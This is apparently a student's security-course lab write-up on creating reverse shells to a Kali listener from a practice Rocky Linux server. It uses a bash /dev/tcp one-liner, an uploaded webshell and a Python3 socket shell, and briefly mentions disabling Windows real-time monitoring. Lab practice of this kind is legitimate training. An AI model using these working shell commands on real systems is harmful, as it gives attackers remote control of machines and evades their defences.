# Overview

"A reverse shell occurs when we convince the target to connect to the attacker.  This vastly simplifies command and control because firewall egress rules are nearly always more permissive than ingress rules.  Even so, Windows 10 will present us with a problem.<br>

In the spirit of living off the land, we will spend some time using target native tools (as opposed to uploading or installing nc on the target) to create a command and control channel between the target and kali.  The "target" is not actually a pen testing target but just a generic Rocky 8.5 Linux server that we can practice on.  Some exercises will leverage our previously exploited systems"

***

# Bash Reverse Shell on Linux
1. Log in to sec335-rocky(10.0.17.200) from Kali
2. On Kali create a nc listener on 4449/tcp -> `nc -lvp 4449`
3. On Rocky Use a native bash reverse shell to connect back to your listener -> `/bin/bash -i >& /dev/tcp/10.0.17.41/4449 0>&1`
    * `ls`<br>
<img width="1509" height="471" alt="Screenshot 2026-04-20 at 4 49 34 PM" src="https://github.com/user-attachments/assets/f3547e0e-a70b-4c0e-84d9-04d56d4d3d24" /><br>

<img width="849" height="398" alt="Screenshot 2026-04-20 at 4 52 17 PM" src="https://github.com/user-attachments/assets/cccfe2ab-a86f-4e81-b675-ce50db032dad" /><br>


# Pippin Reverse Webshell
1. Navigate to the webshell I uploaded in the past lab<br>
<img width="761" height="467" alt="Screenshot 2026-04-20 at 8 19 56 PM" src="https://github.com/user-attachments/assets/42c025f3-6619-4da9-a4a2-892c3ff848f5" /><br>

2. On my Kali -> `nc -lvp 4449`
3. Execute the command that we ran previously to initiate the web command -> `/bin/bash -I >& /dev/tcp/10.0.17.41/4449 0>&1`<br>
<img width="740" height="501" alt="Screenshot 2026-04-20 at 8 22 31 PM" src="https://github.com/user-attachments/assets/45ea3331-4a99-4d6b-b1cf-d95cb47aa8f6" /><br>

# Windows Powershell Reverse Shell
"The following powershell code is run via cmd.exe.  Change ATTACKERIP and ATTACKERPORT to the eth0 IP on kali and port you assigned to a nc listener." ( 

<img width="965" height="234" alt="Screenshot 2026-04-20 at 8 34 19 PM" src="https://github.com/user-attachments/assets/95f40224-9e26-4f7b-9369-c4a3ba6e715b" />


## Turning off real time monitoring
<img width="964" height="144" alt="image" src="https://github.com/user-attachments/assets/42e4cce9-e148-402a-ad50-dbaf93f67694" />
<br>

# Python3 Reverse Shell
`python3 -c 'import socket,subprocess,os; s=socket.socket(socket.AF_INET,socket.SOCK_STREAM); v_ip="10.0.17.41"; s.connect((v_ip,4449)); os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2); v_shell_path="/usr/bin/bash";v_shell_value="-i"; p=subprocess.call([v_shell_path,v_shell_value]);'`<br>
<img width="1495" height="330" alt="Screenshot 2026-04-20 at 8 59 46 PM" src="https://github.com/user-attachments/assets/36ed42ba-a17e-4a6b-81ea-c8591b367aee" />
